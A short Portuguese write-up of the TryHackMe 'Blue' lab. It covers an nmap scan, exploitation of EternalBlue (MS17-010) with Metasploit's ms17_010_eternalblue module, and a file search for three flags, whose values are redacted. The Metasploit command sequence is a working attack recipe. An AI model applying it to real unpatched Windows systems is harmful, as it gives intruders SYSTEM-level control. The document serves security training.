# Blue — TryHackMe

- **Plataforma:** TryHackMe
- **Objetivo:** Explorar a máquina e capturar as três flags.
- **Data estimada:** Junho/2024

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap` para identificar as portas abertas:

```text
Discovered open port 445/tcp  on 10.10.229.179
Discovered open port 139/tcp  on 10.10.229.179
Discovered open port 3389/tcp on 10.10.229.179
Discovered open port 135/tcp  on 10.10.229.179
```

## 2. Exploração — Caminho Fácil (Metasploit / EternalBlue)

Associando o nome da máquina (`Blue`) à vulnerabilidade **EternalBlue (MS17-010)**, abri o Metasploit:

```bash
msfconsole
```

Pesquisei pelo exploit:

```text
search eternal blue
```

O módulo correspondente era o índice `0` (`exploit/windows/smb/ms17_010_eternalblue`). Selecionei-o e configurei as opções obrigatórias:

```text
use 0
set LHOST <SEU_IP>
set RHOSTS <IP_DA_MAQUINA>
run
```

## 3. Captura das Flags

Com a sessão Meterpreter aberta como `NT AUTHORITY\SYSTEM`, busquei pelas flags no sistema:

```cmd
dir /s /b C:\ | findstr /i flag2.txt
```

Após encontrar o diretório contendo `flag2.txt`, localizei também `flag1.txt` e `flag3.txt`:

- **Flag 1:** `<FLAG_REDACTED>`
- **Flag 2:** `<FLAG_REDACTED>`
- **Flag 3:** `<FLAG_REDACTED>`

*(Nota: a subpágina "A Interessante" no Notion ainda estava em branco.)*
